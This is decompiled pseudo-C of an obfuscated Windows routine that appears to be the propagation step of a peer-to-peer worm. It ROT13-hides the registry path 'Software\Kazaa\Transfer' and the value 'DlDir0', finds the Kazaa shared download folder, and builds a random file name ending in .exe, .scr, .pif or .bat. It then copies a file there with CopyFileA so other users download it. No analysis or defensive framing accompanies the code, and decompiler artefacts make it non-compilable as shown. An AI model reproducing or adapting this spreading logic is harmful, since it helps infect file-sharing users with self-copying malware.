extern char g_4f32a0;  // "e"
extern char g_4f32a8;  // "r"
extern char g_4f32b0;  // "f"
extern char g_4f32b8;  // "t"
extern char g_4f392c;

void VM_1()
{
    int <0x4e6f6e653531383136323130[is_2]|Stack bp0, 1 B>;  // [bp+0x0]
    int tmp_29;  // tmp #29
    int tmp_14;  // tmp #14
    int tmp_1087;  // tmp #1087
    int tmp_111;  // tmp #111
    unsigned int v0;  // [bp-0x1a8]
    int tmp_830;  // tmp #830
    int tmp_897;  // tmp #897
    unsigned int v1;  // [bp-0x1a4]
    unsigned int v2;  // [bp-0x1a0]
    char *v3;  // [bp-0x198], Other Possible Types: unsigned int
    unsigned int v4;  // [bp-0x190]
    unsigned int v5;  // [bp-0x18c], Other Possible Types: char *
    unsigned int v6;  // [bp-0x188]
    unsigned int v8;  // [bp-0x184], Other Possible Types: char *, unsigned short
    unsigned short v9;  // [bp-0x182]
    unsigned short v10;  // [bp-0x180]
    char v12;  // [bp-0x170]
    unsigned int v13;  // [bp-0x16c]
    char v14;  // [bp-0x168]
    char v15;  // [bp-0x129]
    char v16;  // [bp-0x128]
    char v17;  // [bp-0x28]
    unsigned int v18;  // [bp-0x8]
    unsigned int v19;  // [bp-0x4]
    unsigned int v20;  // [bp+0x0]
    unsigned int v21;  // [bp+0x4]
    unsigned int v22;  // [bp+0xc]
    unsigned int v23;  // [bp+0x10]
    unsigned int v24;  // [bp+0x14]
    unsigned int v25;  // [bp+0x1c]
    unsigned int v26;  // [bp+0x20]
    unsigned int v27;  // [bp+0x24]
    unsigned int v28;  // [bp+0x28]
    unsigned int v29;  // [bp+0x2c]
    unsigned int v30;  // [bp+0x30]
    unsigned int v31;  // [bp+0x34]
    char *v32;  // [bp+0x38]
    unsigned int v33;  // [bp+0x3c]
    char *v34;  // eax
    unsigned int v35;  // eax
    unsigned int v36;  // eax
    char *v37;  // eax
    unsigned short v38;  // dx
    char *v39;  // eax
    char *v40;  // eax
    unsigned int v41;  // d
    unsigned int v42;  // id
    unsigned int v43;  // ac
    char *v44;  // eax
    unsigned int v45;  // eax
    unsigned int v46;  // eax
    unsigned int v47;  // eax
    char *v48;  // ecx

    v19 = &<0x4e6f6e653531383136323130[is_2]|Stack bp0, 1 B>;
    v18 = 3141592654 ^ &v19;
    v13 = 0x100;
    v34 = GetTickCount();
    srand(v34);
    memset(&v14, NULL, 0x40);
    memset(&v17, NULL, 0x20);
    CiphStr(&v14, "Fbsgjner\\Xnmnn\\Genafsre");
    CiphStr(&v17, "QyQve0");
    memset(&v16, NULL, 0x100);
    v35 = RegOpenKeyExA(0x80000001, &v14, 0, 1, &v12);
    if (!v35)
    {
        v36 = RegQueryValueExA(*((int *)&v12), &v17, NULL, NULL, &v16, &v13);
        if (!v36)
        {
            RegCloseKey(*((int *)&v12));
            if (v16)
            {
                v37 = strlen(&v16);
                v10 = *((char *)(&v15 + v37));
                v9 = (char)v10;
                v38 = ~((char)v9 & (char)v10);
                tmp_29 = (char)v38;
                *((char *)&v38) = (char)v38 + 47;
                v4 = -2070 & ([D] x86g_calculate_eflags_all(0xd<32>, Conv(8->32, (BitwiseNeg Conv(16->8, dx<2>))), 0x0<32>, 0x0<32>) | 514 | 0x200000) | 2069 & ([D] x86g_calculate_eflags_all(0x1<32>, t29, 0x2f<32>, 0x0<32>) | 514 | 0x200000);
                if (*((char *)(&v15 + v37)) == 47)
                {
                    v39 = strlen(&v16);
                    *((char *)(&v15 + v39)) = 92;
                    v4 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | 0x200000;
                }
                v3 = v4;
                v41 = (v3 >> 10 == 1 ? -1 : 1);
                v42 = v3 >> 21 & 1;
                v43 = v3 >> 18 & 1;
                v40 = strlen(&v16);
                tmp_14 = v40;
                tmp_1087 = *((char *)(&v15 + v40));
                *((unsigned short *)&v40) = ~(*((char *)(&v15 + v40)));
                tmp_111 = (char)v40;
                *((char *)&v40) = (char)v40 + 92;
                v9 = (unsigned short)v40;
                v8 = (char)v9;
                v4 = -2070 & ([D] x86g_calculate_eflags_all(0xd<32>, Conv(8->32, (BitwiseNeg (Load(addr=stack_base-388, size=1, endness=Iend_LE) | Load(addr=stack_base-386, size=1, endness=Iend_LE)))), 0x0<32>, 0x0<32>) | 514 | v41 & 0x400 | v42 * 0x200000 & 0x200000 | v43 * 0x40000 & 0x40000) | 2069 & ([D] x86g_calculate_eflags_all(0x1<32>, t111, 0x5c<32>, 0x0<32>) | 514 | v41 & 0x400 | v42 * 0x200000 & 0x200000 | v43 * 0x40000 & 0x40000);
                v3 = tmp_14;
                if (tmp_1087 != 92)
                {
                    v2 = v4;
                    v41 = (v2 >> 10 == 1 ? -1 : 1);
                    v42 = v2 >> 21 & 1;
                    v43 = v2 >> 18 & 1;
                    v44 = strcat(&v16, "\\");
                    v4 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v41 & 0x400 | (v2 >> 21 & 1) * 0x200000 & 0x200000 | (v2 >> 18 & 1) * 0x40000 & 0x40000;
                    v3 = v44;
                }
                v24 = 0xf0000;
                v27 = &v19;
                v20 = "QyQve0";
                v30 = &v16;
                v29 = &g_4f3294;
                v32 = v3;
                v22 = strlen;
                v23 = v4;
                v33 = strcat;
                v26 = "QyQve0";
                v25 = 138783;
                v19 = 514 | v41 & 0x400 | v42 * 0x200000 & 0x200000 | v43 * 0x40000 & 0x40000;
                v21 = 514 | v41 & 0x400 | v42 * 0x200000 & 0x200000 | v43 * 0x40000 & 0x40000;
                v28 = rand;
                v19 = 514 | v41 & 0x400 | v42 * 0x200000 & 0x200000 | v43 * 0x40000 & 0x40000;
                v31 = 514 | v41 & 0x400 | v42 * 0x200000 & 0x200000 | v43 * 0x40000 & 0x40000;
                v45 = rand();
                v5 = v45 & 2147483655;
                if ((v45 & 2147483655) < 0)
                {
                    v8 = (v5 - 1 | ~(7)) + 1;
                    v5 = v8;
                }
                v8 = (&g_4f392c)[v5];
                v46 = strlen(&v16);
                strcpy(&(&v16)[v46], v8);
                strcat(&v16, ".");
                v47 = rand();
                v0 = (~(v47 >> 31) + 1 CONCAT v47) /m 6 >> 32;
                if (!(int)((~(v47 >> 31) + 1 CONCAT v47) /m 6 >> 32))
                {
LABEL_353235303537353534373839303630:
                    strcat(&v16, "ex");
                    v5 = &g_4f32a0;
                }
                else
                {
                    v8 = ~(v0) + 1;
                    v6 = v8;
                    tmp_830 = v8;
                    v8 = ~(v6 & v8);
                    v0 = v8;
                    if (!~(v6 & tmp_830))
                        goto LABEL_353235303537353534373839303630;
                    v8 = ~(~(v0) + 1);
                    v1 = v8;
                    if (v0 != 1)
                    {
                        v8 = ~(v1) + 1;
                        v6 = v8;
                        tmp_897 = v8;
                        v8 = ~(v6 & v8);
                        v1 = v8;
                        if (~(v6 & tmp_897))
                        {
                            if (v1 != 1)
                            {
                                strcat(&v16, "ba");
                                v5 = &g_4f32b8;
                                goto LABEL_353337303939323534313532363130;
                            }
                            else
                            {
                                strcat(&v16, "pi");
                                v5 = &g_4f32b0;
                                goto LABEL_353337303939323534313532363130;
                            }
                        }
                    }
                    strcat(&v16, "sc");
                    v5 = &g_4f32a8;
LABEL_353337303939323534313532363130:
                }
                strcat(&v16, v5);
                CopyFileA(v48, &v16, 1);
            }
        }
    }
    return;
}
